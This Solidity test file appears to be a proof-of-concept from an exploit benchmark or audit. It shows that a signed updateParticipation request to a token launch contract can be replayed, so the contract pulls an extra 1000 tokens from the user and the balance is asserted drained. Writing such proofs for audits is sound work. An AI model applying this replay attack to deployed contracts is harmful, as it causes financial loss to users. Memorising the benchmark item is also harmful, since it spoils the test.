// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_212_L10_r1 is ExhibitHarness {
    function _participate() private {
        uint256 amt = 500 * 10 ** launch.tokenDecimals();
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: testLaunchParticipationId,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: amt,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(user1);
        currency.approve(address(launch), type(uint256).max);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _updateReq() private view returns (UpdateParticipationRequest memory) {
        return UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: testLaunchParticipationId,
            newLaunchParticipationId: bytes32("newParticipationId"),
            userId: testUserId,
            userAddress: user1,
            tokenAmount: 1000 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
    }

    function exploit() internal override {
        _setupLaunchGroup();
        _victim(user1);
        _attacker(user1);
        _protocol(address(launch));
        _measureToken(address(currency));
        _impact("token_decimals", 18);

        _participate();

        UpdateParticipationRequest memory ureq = _updateReq();
        bytes memory usig = _signRequest(abi.encode(ureq));

        // First valid update: prev 500e18 -> new 1000e18, transfers 500e18 extra
        vm.prank(user1);
        launch.updateParticipation(ureq, usig);

        // Replay identical signed calldata: prevInfo.currencyAmount is now 0,
        // so it transfers the full 1000e18 again.
        uint256 balBefore = currency.balanceOf(user1);
        vm.prank(user1);
        launch.updateParticipation(ureq, usig);
        uint256 balAfter = currency.balanceOf(user1);

        uint256 expectedExtra = 1000 * 10 ** launch.tokenDecimals();
        assertEq(balBefore - balAfter, expectedExtra, "replay did not drain extra funds");

        ParticipationInfo memory info = launch.getParticipationInfo(bytes32("newParticipationId"));
        assertEq(info.currencyAmount, expectedExtra, "recorded currencyAmount mismatch");
        assertEq(currency.balanceOf(user1), 0, "user1 should be drained");
    }
}
